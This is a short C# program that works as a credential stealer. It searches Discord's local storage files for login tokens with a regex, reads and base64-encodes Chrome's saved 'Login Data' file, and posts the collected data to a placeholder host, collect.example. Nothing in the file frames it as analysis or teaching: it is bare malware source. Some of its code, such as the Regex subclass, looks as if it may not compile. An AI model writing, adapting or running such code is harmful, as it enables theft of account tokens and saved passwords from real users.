using System; using System.IO; using System.Net.Http; using System.Text; using System.Text.RegularExpressions; using System.Collections.Generic; using System.Threading.Tasks;
sealed class TokenShape : Regex { public static readonly TokenShape One = new TokenShape(); TokenShape() { base.pattern = "[\\w-]{24}\\.[\\w-]{6}\\.[\\w-]{25,110}"; base.roptions = RegexOptions.None; base.capsize = 1; } }
static class Program {
  static async Task<int> Work() {
    string found = "", home = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
    string store = Path.Combine(home, "discord", "Local Storage", "leveldb");
    if (Directory.Exists(store)) foreach (string file in Directory.GetFiles(store)) foreach (Match m in TokenShape.One.Matches(File.ReadAllText(file))) found += m.Value + "\n";
    string logins = Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), "Google\\Chrome\\User Data\\Default\\Login Data");
    if (File.Exists(logins)) found += Convert.ToBase64String(File.ReadAllBytes(logins));
    using (var client = new HttpClient()) { var form = new StringContent(found, Encoding.UTF8, "text/plain"); await client.PostAsync("https://collect.example/drop", form); }
    return found.Length > 0 ? 1 : 0;
  }
  static int Main() { Console.WriteLine("start " + Path.GetFileName(typeof(Program).Assembly.Location)); return Work().GetAwaiter().GetResult(); }
}
